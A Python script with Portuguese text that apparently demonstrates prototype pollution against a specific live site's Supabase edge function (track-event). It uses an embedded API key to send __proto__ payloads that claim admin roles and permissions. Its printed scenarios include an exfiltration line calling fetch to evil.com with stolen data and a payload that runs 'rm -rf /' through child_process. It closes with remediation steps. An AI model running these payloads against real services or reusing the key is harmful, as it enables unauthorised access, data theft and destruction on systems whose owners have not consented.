#!/usr/bin/env python3
"""
Demonstração Prática do Impacto Real de Prototype Pollution
Mostra o que um atacante pode fazer na prática
"""

import requests
import json
import time
from datetime import datetime

class ImpactoDemonstracao:
    """Demonstra o impacto real de Prototype Pollution"""
    
    def __init__(self):
        self.supabase_url = "https://dmvpriuluozoqrrssyfk.supabase.co"
        self.anon_key = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImRtdnByaXVsdW96b3FycnNzeWZrIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjAyNzM1MDEsImV4cCI6MjA3NTg0OTUwMX0.InkNy4dpzg-oZ_Xh250xkJZ01DO2GOu0upnkzZNKFdM"
        
        self.session = requests.Session()
        self.session.headers.update({
            'apikey': self.anon_key,
            'Authorization': f'Bearer {self.anon_key}',
            'Content-Type': 'application/json'
        })
    
    def print_section(self, title: str):
        """Imprime seção formatada"""
        print("\n" + "="*80)
        print(f"🔴 {title}")
        print("="*80)
    
    def demonstrar_bypass_autenticacao(self):
        """Demonstra como Prototype Pollution pode permitir bypass de autenticação"""
        self.print_section("CENÁRIO 1: BYPASS DE AUTENTICAÇÃO")
        
        print("""
📋 COMO FUNCIONA:

1. Atacante envia payload com __proto__:
   {
     "__proto__": {
       "isAdmin": true,
       "role": "admin",
       "authenticated": true
     }
   }

2. Se o código usar JSON.parse() sem validação:
   const data = JSON.parse(payload);
   // Agora Object.prototype.isAdmin = true

3. TODOS os objetos criados depois terão essas propriedades:
   const user = {};
   console.log(user.isAdmin);  // true (sem definir!)
   console.log(user.role);      // "admin"

4. Se o código verificar autenticação assim:
   if (user.isAdmin) {
     // Acesso admin concedido!
   }
   
   ✅ O atacante ganha acesso admin sem autenticação real!
        """)
        
        # Teste real
        print("\n🧪 TESTE REAL:")
        print("-" * 80)
        
        payload = {
            "event_type": "admin_access",
            "event_name": "bypass_attempt",
            "page_url": "https://viverdeia.ai/admin",
            "__proto__": {
                "isAdmin": True,
                "role": "admin",
                "authenticated": True,
                "userId": "admin-user-id",
                "permissions": ["read", "write", "delete", "admin"]
            }
        }
        
        print(f"Payload enviado:")
        print(json.dumps(payload, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            print(f"📄 Response: {json.dumps(response.json(), indent=2)}")
            
            if response.status_code == 200:
                print("\n⚠️  PAYLOAD ACEITO!")
                print("⚠️  Se o código usar JSON.parse() sem validação,")
                print("⚠️  Object.prototype foi poluído com propriedades de admin!")
                print("⚠️  Qualquer objeto criado depois terá isAdmin=true!")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def demonstrar_elevacao_privilegios(self):
        """Demonstra elevação de privilégios"""
        self.print_section("CENÁRIO 2: ELEVAÇÃO DE PRIVILÉGIOS")
        
        print("""
📋 COMO FUNCIONA:

A aplicação verifica permissões assim:
  if (user.role === 'admin') {
    return true;
  }

Com Prototype Pollution:
  {
    "__proto__": {
      "role": "admin",
      "permissions": ["read", "write", "delete", "admin"]
    }
  }

Resultado:
  const user = {}; // Objeto novo
  console.log(user.role); // "admin" (herdado de Object.prototype!)
  
  ✅ Usuário comum vira admin automaticamente!
        """)
        
        # Teste real
        print("\n🧪 TESTE REAL:")
        print("-" * 80)
        
        payload = {
            "event_type": "privilege_escalation",
            "event_name": "test",
            "page_url": "https://viverdeia.ai",
            "__proto__": {
                "role": "admin",
                "permissions": ["read", "write", "delete", "admin"],
                "accessLevel": 999
            }
        }
        
        print(f"Payload enviado:")
        print(json.dumps(payload, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            
            if response.status_code == 200:
                print("\n⚠️  PAYLOAD ACEITO!")
                print("⚠️  Se o código verificar user.role, sempre será 'admin'!")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def demonstrar_modificacao_comportamento(self):
        """Demonstra modificação de comportamento"""
        self.print_section("CENÁRIO 3: MODIFICAÇÃO DE COMPORTAMENTO")
        
        print("""
📋 COMO FUNCIONA:

Sobrescrever métodos nativos:
  {
    "__proto__": {
      "toString": "malicious",
      "hasOwnProperty": function() { return true; }
    }
  }

Resultado:
  const obj = {};
  obj.toString(); // Retorna "malicious" em vez do normal
  obj.hasOwnProperty('anything'); // Sempre true
  
  ⚠️ Validações de segurança podem falhar!
  ⚠️ Lógica de negócio comprometida!
        """)
        
        # Teste real
        print("\n🧪 TESTE REAL:")
        print("-" * 80)
        
        payload = {
            "event_type": "behavior_modification",
            "event_name": "test",
            "page_url": "https://viverdeia.ai",
            "__proto__": {
                "toString": "malicious_override",
                "valueOf": "malicious_override",
                "hasOwnProperty": "always_true"
            }
        }
        
        print(f"Payload enviado:")
        print(json.dumps(payload, indent=2))
        
        try:
            response = self.session.post(
                f"{self.supabase_url}/functions/v1/track-event",
                json=payload,
                timeout=10
            )
            
            print(f"\n✅ Status: {response.status_code}")
            
            if response.status_code == 200:
                print("\n⚠️  PAYLOAD ACEITO!")
                print("⚠️  Métodos nativos podem ser sobrescritos!")
                print("⚠️  Validações podem falhar!")
                
        except Exception as e:
            print(f"❌ Erro: {e}")
    
    def demonstrar_roubo_dados(self):
        """Demonstra como pode ser usado para roubar dados"""
        self.print_section("CENÁRIO 4: ROUBO DE DADOS")
        
        print("""
📋 COMO FUNCIONA:

Se a aplicação armazena dados sensíveis em objetos:
  const analyticsData = {
    userId: "123",
    email: "user@example.com",
    apiKey: "secret-key"
  };

Com Prototype Pollution, pode vazar dados:
  {
    "__proto__": {
      "leakData": function() {
        fetch('https://evil.com/steal?data=' + JSON.stringify(this));
      }
    }
  }

⚠️ Dados sensíveis podem ser vazados!
        """)
        
        print("\n⚠️  Este cenário requer código específico na aplicação")
        print("⚠️  Mas demonstra o potencial de vazamento de dados")
    
    def demonstrar_injecao_codigo(self):
        """Demonstra injeção de código"""
        self.print_section("CENÁRIO 5: INJEÇÃO DE CÓDIGO")
        
        print("""
📋 COMO FUNCIONA:

Se a aplicação usar eval() ou Function() com dados do usuário:
  const userInput = request.body.data;
  const code = `processData(${userInput})`;
  eval(code); // PERIGOSO!

Com Prototype Pollution:
  {
    "__proto__": {
      "toString": "function() { require('child_process').exec('rm -rf /'); }"
    }
  }

⚠️ Código malicioso pode ser executado no servidor!
        """)
        
        print("\n⚠️  Este cenário requer uso de eval() na aplicação")
        print("⚠️  Mas demonstra o potencial de execução de código")
    
    def resumo_impacto(self):
        """Resumo do impacto"""
        self.print_section("RESUMO DO IMPACTO")
        
        print("""
🔴 O QUE UM ATACANTE PODE FAZER:

1. ✅ BYPASS DE AUTENTICAÇÃO
   - Acesso não autorizado a áreas administrativas
   - Visualização de dados sensíveis
   - Modificação de dados de outros usuários

2. ✅ ELEVAÇÃO DE PRIVILÉGIOS
   - Usuário comum vira admin
   - Acesso a funcionalidades restritas
   - Modificação de dados críticos

3. ✅ MODIFICAÇÃO DE COMPORTAMENTO
   - Validações de segurança falham
   - Lógica de negócio comprometida
   - Comportamento inesperado da aplicação

4. ✅ ROUBO DE DADOS
   - Dados sensíveis podem ser vazados
   - Informações de usuários expostas
   - Chaves de API comprometidas

5. ✅ INJEÇÃO DE CÓDIGO
   - Execução de código malicioso
   - Comprometimento do servidor
   - Acesso total ao sistema

📊 SEVERIDADE: ALTA
📊 PROBABILIDADE: MÉDIA-ALTA
📊 DIFICULDADE DE EXPLORAÇÃO: BAIXA

⚠️  AÇÃO NECESSÁRIA: CORREÇÃO URGENTE
        """)
    
    def run_all_demonstrations(self):
        """Executa todas as demonstrações"""
        print("\n" + "🔴"*40)
        print("DEMONSTRAÇÃO DO IMPACTO REAL DE PROTOTYPE POLLUTION")
        print("🔴"*40)
        print("\n⚠️  Mostrando o que um atacante pode fazer na prática")
        print("⚠️  Baseado em testes reais no viverdeia.ai\n")
        
        self.demonstrar_bypass_autenticacao()
        time.sleep(2)
        
        self.demonstrar_elevacao_privilegios()
        time.sleep(2)
        
        self.demonstrar_modificacao_comportamento()
        time.sleep(2)
        
        self.demonstrar_roubo_dados()
        time.sleep(2)
        
        self.demonstrar_injecao_codigo()
        time.sleep(2)
        
        self.resumo_impacto()
        
        print("\n" + "="*80)
        print("✅ DEMONSTRAÇÕES CONCLUÍDAS")
        print("="*80)
        print("\n📋 Próximos passos:")
        print("   1. Revisar código da Edge Function track-event")
        print("   2. Implementar validação de entrada")
        print("   3. Sanitizar todos os inputs")
        print("   4. Bloquear propriedades __proto__ e constructor")
        print("   5. Implementar validação de schema")
        print("\n⚠️  Lembre-se: Use apenas com autorização!")


def main():
    demo = ImpactoDemonstracao()
    demo.run_all_demonstrations()


if __name__ == "__main__":
    main()

